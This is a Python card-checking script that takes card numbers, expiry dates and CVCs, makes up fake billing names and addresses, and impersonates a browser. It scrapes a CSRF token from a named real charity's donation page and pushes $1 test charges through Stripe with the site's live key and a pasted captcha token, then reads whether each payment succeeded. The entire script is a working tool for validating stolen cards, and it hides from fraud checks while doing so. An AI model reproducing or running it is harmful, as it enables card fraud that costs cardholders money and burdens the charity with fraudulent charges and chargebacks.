from curl_cffi import requests
from fake_useragent import UserAgent
from faker import Faker
import uuid
import time
import re

ua = UserAgent()
fake = Faker()
session = requests.Session(impersonate="chrome")

# Card input (format: CC|MM|YY|CVC)
card_input = input("Enter card details (CC|MM|YY|CVC): ")
card_number, exp_month, exp_year, cvc = card_input.split('|')

# Hardcoded values
CHARGE_AMT = '1'
COUNTRY = 'United States'

# Generate dynamic session IDs
guid = str(uuid.uuid4())
muid = str(uuid.uuid4()).replace('-', '')
sid = str(uuid.uuid4()).replace('-', '')
client_session_id = str(uuid.uuid4())

# Generate fake billing info
fake_name = fake.name()
fake_email = fake.email()
fake_address = fake.street_address()
fake_city = fake.city().upper()
fake_state = fake.state()
fake_zip = fake.zipcode()
print(f"[Billing] Name: {fake_name} | Email: {fake_email}")

# Fetch CSRF token from donation page
response = session.get('https://www.cambodianchildrensfund.org/donate')
csrf_match = re.search(r'csrfTokenValue["\']?\s*:\s*["\']([^"\']+)', response.text)
if not csrf_match:
    csrf_match = re.search(r'name=["\']CRAFT_CSRF_TOKEN["\'] value=["\']([^"\']+)', response.text)
csrf_token = csrf_match.group(1) if csrf_match else ''
print(f"[CSRF] Token: {csrf_token[:50]}...")

# Calculate timestamps
start_time = int(time.time())
time_on_page = 120000

headers = {
    'authority': 'api.stripe.com',
    'accept': 'application/json',
    'accept-language': 'en-GB,en-US;q=0.9,en;q=0.8',
    'content-type': 'application/x-www-form-urlencoded',
    'origin': 'https://js.stripe.com',
    'referer': 'https://js.stripe.com/',
    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': '"Android"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-site',
    'user-agent': ua.random,
}

data = f'type=card&billing_details[name]={fake_name}&billing_details[email]={fake_email}&billing_details[address][postal_code]={fake_zip}&card[number]={card_number}&card[cvc]={cvc}&card[exp_month]={exp_month}&card[exp_year]={exp_year}&guid={guid}&muid={muid}&sid={sid}&payment_user_agent=stripe.js%2Fd91f4a8494%3B+stripe-js-v3%2Fd91f4a8494%3B+card-element&referrer=https%3A%2F%2Fwww.cambodianchildrensfund.org&time_on_page={time_on_page}&client_attribution_metadata[client_session_id]={client_session_id}&client_attribution_metadata[merchant_integration_source]=elements&client_attribution_metadata[merchant_integration_subtype]=card-element&client_attribution_metadata[merchant_integration_version]=2017&client_attribution_metadata[wallet_config_id]=df550d7c-427f-49ea-b5a1-e005ae11c874&key=pk_live_DGW85ChDUW5UGKXzLtL9FJjl00jk99bv7l&radar_options[hcaptcha_token]=P1_eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJwZCI6MCwiZXhwIjoxNzgxNTI5NjMyLCJjZGF0YSI6ImovaWw2MG5vYUN6VFBXZHR6SktCUWtmelRQNUNUSUlhTDVRYTIzNng2REovc3kyS0cwUkN0UWhFeFlqN0pvMkFiMXdJeTRtQ1F4R09ZM1B5WERUOGd4Zkg5U1NkeHBmQ0xTT1pTQ0t6RTFWWmZReEdjdEE4ZFJYcXNONnlMM0o1eFFWWmJ3RytIRW1Fc0c3QmxQMmlBUXRUenhhdU9ITjVITmVOV1hiWlpXcHppMGtINGhsNEo5MUVEUm1WOHh1Uy9SekRTVXUwamxUWVVxQUJkQmxOcUNCbW1KVVhIbUhKNVdtMFpKMm9qYXdqM2J5SXRxdjJMYW1zYlBFUTVFRk5Jckk1Qzk3THJZN0EzcVNsbzBZaWp3amVyZjMvTW9aS043dTUwOXZhYzZBeVEvOXZwcFFFTWFVZ2pLNjF0OHVKbHZmTlVCSk40UERhbTVIN2pJbjNFYjE0ZE5jck50UFUyUEc0OWR4R3lVND1VUy9tR1BNenBYVXF5WHl5IiwicGFzc2tleSI6IkU3eit6TUQwWXNNL3Z6RG1GcUtneGlYOXlIRHJ4WWRIMlNRRTcyNkRmV0xheGVDclVOWWdtR2VjK0gyaWVwUHo4V3gxM0QyZ1NoTGxlVkdCclBnQVlWem85dlRkR0YydmgzOXQyTWh2aER6ZzhhNmxzOEtrNEFxQlpmSml5eFhJcnpMUm9EWGVmUkhpSmUyK0s1Mm9QVjd5UHNkZWV1VFhndEtoTDh5bS9oRWtBZGJMc25QVjlsclFha1YwRzJWZkxvT0loRzdZYm5qclVPcENtWEV0YTV2NVpqVTRpUXhYTjhQT2g3MWpiYUJQTXRwcFR1LzVESkpJWGVKYUtTQUV0Umd2dDRETmtxU1NVWjRrbXBDc2x2V09yaTUrUVkrT1Zkb2l0cXZzYVR0U0NFdU9NSW80Rkg5S3VzbDdZOVBLYlNjNnZheDZjQW9xb1FCQllZQmc0RTJqQ29IL3hRMUVDVWc1Vno0bmpMQlVNZzVJQVBDeHpCYTEvMUh3aktYaHhCajlwNS9IanA5N1NjbHVtSEJKNGZ1T2JSL2xUaUl1RzY1V3FsS3BOS3E5NnltZzh1eXZIbktvRENRYmw4dUprNmgycUFzcldZSHlSYk1UbzBXZ0ZOUXdDUnRFNHE3MFg3bjFtajRaZFVnSUNlVzJjU3JsdkVPSEZUV0FoaXQ3TFZJVlRUZmFweFlJUGlGYStNYzZwb0JleFFUeEZ1Q3phcS9zRFJGV3JIaVpzU3lVa3pGS2FJUGpBQ0NUYTRuVzgwNXF3V2R2ZFFtMUZKWjl4RTEwY003MUcwTDhkL20wSllYOG9tdEU1aVNqc09FNXI2WmoxbzRHVGVtUVdHUHFTeExVajVnR2t0VWdaSGRERm5TdjZLeVFFYUdZVTg0YU1LWjF0eGpEWW1aaGovOENtMTJTWm9leFlKWUh0dVIxME5YSnExTXgrK0gxVDVwbEQ2UXYvc1NoQThqUkZ5N3ZUZENyRWZ6LytKSHV2aElOSTFzVWxKdjFEQXNZUzRpQXEzUkxPOEk5Y2g4cXExUmxuS3JUQ2tVNEhsSEJnOTE0UGJyck5vT0ZZMkRMc0QzbnErNW1TdktHZWFIYTNxa2JrUm80Qi9rUDFsRFprNGd6eTVkR1gwei96OHo2dzB2VWZLVThXYjJKVGhIL0FwL2lyZWV6NmVmei9WYWVoRU5Mb1psTWVxMFE2TE1YK3p0MWZLTC9kazhQQlRXRUZGTUMrOHVZdm03TWZSWktaZlRseU1ZZGQxZFFHdUFaUEIwQ0xHZVZ4a1BzbmlCbUFrTVI2cmJ1UW50Ung1c3pPS0NrWjFMUkFHU2VxWGJqenhHZXV4andvbjAzdm9RMGdjem4wQkU1NXM0OGtab3ppT2E1d1hJTUhaMEtqSUVrRzhkKzYwS3F3Q08xYlVOQnVDRjVwVWtnbkkvbW9XOGFEZWdVbEorZzBROVVZaGxlM2RhaDhhM01YdEtRdzVBWExSRnNNM1FibDZjZXh1VElEUTdJUWRJQ1RmYzdWcE1EWjZUTUlmdkVzWGwwRWd0ZTZ3TjZtWUY4N0NvckpaTHRRWitGVjQ2QlZKc0pjQVFEbGJZOUphT3JLV21hdkJlUWpQSVdDdVlnYVJmSnFvZFdDN21kMXVVMlowYWxzZFlzQmFEM2EzWnVERzhMeGladi9UZVVqTGt3TVVveEVrakxkcXN1RTZFTmczS0FLZWhqUjhYcjcxQlhrbFVHNUUzT0ErRno1Tlh3R0ZlYjdiK29aaU50aWRncE5zV1VWVVB1Nmc2eWNNQjFvTmRUeXlDMlRlUEx4K1JkYUFyN1dkZjBtZHdzYkdqQ05tSEJpRlYzRlpPTUtOUmZuaTlUUkEzK2ZQbXhGODk4SDlqTTRnQzdhS1pPN0dxcE9xS2ErdnFzRlJ0L0crL3JvV1E2NkdzNmNGTm1BWkRoaGRQOEJwdE5xU0J4SEFadEwybml1VXpPeEV3aHJ3enVadkhEcHV0aGRlOTlYRkVPSnVKaFJwaGp5aXp2OFJhRzJuZSttN2lTN0Fzd1ZMYzhBeHRXa3EzQlR6Q3pHN2FyR0ZNK3dxMDNzL2NkL1BVZWNGNDZHMWlXamNJUlZOMzV1dmRPZXZMaDRNQUNldVRIbTZzRDM0aEhlL1lGRy9MdkdRMnZ1ZUtEQThReVJXSGpqT25oWERiZUZlYzhFWjBqcUtSeWd6TC9xRElzOFU0ZWNTYTkyNUJjbkVpaHAzUzB0eHBGV0ptMEFxNFp4K2ZEWVZtZ3ZldEdqNGN1SkpwcUkzRXJnMURiNjJzdzYrNHRPOU94VDdaTGpjNUdxc3VlbkR5QzlHUDlmVGlsbzVvMjVyanliMitjWVo1OGZ1M0dIeG5Qem0wT0ZoQ1dPbW1xaFJ6K0NxSFBMWkRtbTdnTXJTUzN6cVlaK1NjeEtqUDUvRHZoa3VIWkdpdEM0TE5DdTdhdXI1Q1lFRFpOdk5jSVZpYW9ubDRwRUxkNnRVUkhvbjdFa2N4SGR5OXpRd2R3d0FMRGUzWjY5WXg2UWZjbENpNmlzd2lHVFVFbjRzc2NRS1hTdDliV0RUcGd2ODRWSGxzbVBYV3RxbGp2VCtGMmZUbHRmckd2N2NaN0JTazBFRkR5M0hlS0pENnAvZ3hKUU9LdjU1Z3g3MWkyQVd0M0d2eHFPNTZXcElNenhDMThYN1RvWm55RURlMEc2cEIzUWc9PSIsImtyIjoiMTJjMzMxZjUiLCJzaGFyZF9pZCI6MjU5MTg5MzU5fQ.XfWDJyqIUrxLxavY5la4YJQnaeb1azulFMDiUSLfm3Y'

response = session.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
print(f"[Stripe API] Status: {response.status_code}")
if response.status_code == 200:
    payment_method_id = response.json().get('id')
    print(f"[Stripe API] Payment Method ID: {payment_method_id}")
else:
    print(f"[Stripe API] Error: {response.text}")
    exit()

# Split name for form
first_name, last_name = fake_name.split(' ', 1) if ' ' in fake_name else (fake_name, '')

headers = {
    'authority': 'www.cambodianchildrensfund.org',
    'accept': '*/*',
    'accept-language': 'en-GB,en-US;q=0.9,en;q=0.8',
    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'origin': 'https://www.cambodianchildrensfund.org',
    'referer': 'https://www.cambodianchildrensfund.org/donate',
    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': '"Android"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-origin',
    'user-agent': ua.random,
    'x-requested-with': 'XMLHttpRequest',
}

from urllib.parse import quote
form_data_str = f'tfa_3008=tfa_3009&tfa_3007=false&tfa_3015={quote(COUNTRY)}&tfa_2811=tfa_2819&tfa_2820={CHARGE_AMT}&tfa_2832=&tfa_2825=tfa_2826&tfa_3346=&tfa_3347={CHARGE_AMT}&tfa_2229={quote(fake_name)}&tfa_2958=&tfa_2960=&tfa_3508=&tfa_3380=&tfa_3506=&tfa_2964=&tfa_2236={quote(first_name)}&tfa_3006={quote(last_name)}&tfa_2235={quote(fake_email)}&tfa_2240={quote(fake_address)}&tfa_2242={quote(fake_city)}&tfa_2956={quote(fake_state)}&tfa_2554={fake_zip}&tfa_2861={quote(COUNTRY)}&tfa_2557=&tfa_2558=&tfa_3470=once&tfa_2979=&tfa_2981=&tfa_2983=&tfa_2985=&tfa_2987=&tfa_2989=&tfa_2991=&tfa_2993=We%20will%20never%20sell%20your%20data%20and%20we%20work%20hard%20to%20keep%20your%20details%20secure.%20You%20can%20change%20your%20mind%20anytime%20by%20emailing%20%3Ca%20target%3D%22_blank%22%20href%3D%22mailto%3Ainfo%40cambodianchildrensfund.org%22%3Einfo%40cambodianchildrensfund.org%3C%2Fa%3E.%20For%20further%20details%20on%20how%20your%20data%20is%20used%20and%20stored%2C%20refer%20to%20our%20Privacy%20Policy.&tfa_2995=&tfa_2997=&tfa_2999=&tfa_3001=&tfa_3003=&tfa_dbCounters=555-ec7920b9523225714387c19c4679172a&tfa_dbFormId=4842588&tfa_dbResponseId=&tfa_dbControl=da0053756c35be8b8915e24e40681596&tfa_dbWorkflowSessionUuid=&tfa_dbTimeStarted={start_time}&tfa_dbVersionId=5&tfa_switchedoff=tfa_3498%2Ctfa_3317%2Ctfa_3379%2Ctfa_3369%2Ctfa_2851%2Ctfa_2854%2Ctfa_2847%2Ctfa_3404%2Ctfa_2824%2Ctfa_3327%2Ctfa_2833%2Ctfa_3440'

data = {
    'isRecurring': 'false',
    'paymentMethodId': payment_method_id,
    'chargeAmt': CHARGE_AMT,
    'country': COUNTRY,
    'CRAFT_CSRF_TOKEN': csrf_token,
    'formData': form_data_str,
    'commsOptIn': 'false',
}

response = session.post(
    'https://www.cambodianchildrensfund.org/actions/ccf-utilities-module/donation/process-donation',
    headers=headers,
    data=data,
)
print(f"[Donation API] Status: {response.status_code}")
if response.status_code == 200:
    try:
        resp_json = response.json()
        payment_intent_id = resp_json.get('stripeResponse', {}).get('intent', {}).get('id')
        if not payment_intent_id:
            print(f"[Donation API] Error: {resp_json.get('error', 'Unknown error')}")
            exit()
        print(f"[Donation API] Payment Intent ID: {payment_intent_id}")
    except:
        print(f"[Donation API] Response: {response.text}")
        exit()
else:
    print(f"[Donation API] Error: {response.text}")
    exit()

headers = {
    'authority': 'www.cambodianchildrensfund.org',
    'accept': '*/*',
    'accept-language': 'en-GB,en-US;q=0.9,en;q=0.8',
    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'origin': 'https://www.cambodianchildrensfund.org',
    'referer': 'https://www.cambodianchildrensfund.org/donate',
    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': '"Android"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-origin',
    'user-agent': ua.random,
    'x-requested-with': 'XMLHttpRequest',
}

data = {
    'isRecurring': 'false',
    'paymentMethodId': payment_method_id,
    'chargeAmt': CHARGE_AMT,
    'country': COUNTRY,
    'CRAFT_CSRF_TOKEN': csrf_token,
    'formData': form_data_str,
    'commsOptIn': 'false',
    'paymentIntentId': payment_intent_id,
}

response = session.post(
    'https://www.cambodianchildrensfund.org/actions/ccf-utilities-module/donation/check-payment-intent-status',
    headers=headers,
    data=data,
)

print(f"[Payment Status] Status: {response.status_code}")
if response.status_code == 200:
    try:
        print(f"[Payment Status] Response: {response.json()}")
    except:
        print(f"[Payment Status] Response: {response.text}")
else:
    print(f"[Payment Status] Error: {response.text}")

